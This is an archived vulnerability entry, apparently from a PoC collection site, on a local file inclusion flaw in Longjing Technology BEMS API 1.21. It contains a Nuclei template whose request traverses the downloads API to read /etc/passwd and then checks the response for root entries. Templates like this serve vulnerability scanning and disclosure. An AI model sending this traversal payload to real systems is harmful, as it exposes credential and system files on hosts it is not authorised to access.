---
title: 'bems-api-lfi: Longjing Technology BEMS API 1.21 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Longjing Technology BEMS API 1.21
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/bems-api-lfi.yaml
biupoc_url: https://poc.biu.life/ti/wnF62my0JEKjOgMPI9b8nSndyxgHQi08PElXzO8LT1-lEgXdZuiuuht5z_h8EChAFF_hbS53aZ5RSvkl8_-nLOhtQnahbDPyavX2_zQ0URu__kVOKZe19x37QrKK
references:
- https://gist.github.com/siberkampus/8f640eaeb1cebdc1ffeec85bc40e3754
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Longjing-Technology-BEMS-API-1.21-Remote-Arbitrary-File-Download.json
- https://www.zeroscience.mk/
- https://www.redpacketsecurity.com/cisa-vulnerability-summary-for-the-week-of-november-10-2025/
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
---

# bems-api-lfi: Longjing Technology BEMS API 1.21 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wnF62my0JEKjOgMPI9b8nSndyxgHQi08PElXzO8LT1-lEgXdZuiuuht5z_h8EChAFF_hbS53aZ5RSvkl8_-nLOhtQnahbDPyavX2_zQ0URu__kVOKZe19x37QrKK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Longjing Technology BEMS API 1.21
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Longjing Technology BEMS API 1.21 is vulnerable to local file inclusion. Input passed through the fileName parameter through the downloads API endpoint is not properly verified before being used to download files. This can be exploited to disclose the contents of arbitrary and sensitive files through directory traversal attacks.

## PoC

```yaml
id: bems-api-lfi

info:
  name: Longjing Technology BEMS API 1.21 - Local File Inclusion
  author: gy741
  severity: high
  description: Longjing Technology BEMS API 1.21 is vulnerable to local file inclusion. Input passed through the fileName parameter through the downloads API endpoint is not properly verified before being used to download files. This can be exploited to disclose the contents of arbitrary and sensitive files through directory traversal attacks.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5657.php
    - https://packetstormsecurity.com/files/163702/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: lfi,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/downloads?fileName=../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210088ee75aee1bd83c8ca63e6da159f3f092d15eb6f64849c244cda1b3b7a52ba27022100f91f1c57a43129fa9868dc6f851099d5b1e48019eaa8748af4cea658729840a1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bems-api-lfi-longjing-technology-bems-api-1-21-local-file-inclusion.yaml`](../../pocs/2025/2025_bems-api-lfi-longjing-technology-bems-api-1-21-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/bems-api-lfi.yaml
- https://gist.github.com/siberkampus/8f640eaeb1cebdc1ffeec85bc40e3754
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Longjing-Technology-BEMS-API-1.21-Remote-Arbitrary-File-Download.json
- https://www.zeroscience.mk/
- https://www.redpacketsecurity.com/cisa-vulnerability-summary-for-the-week-of-november-10-2025/
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
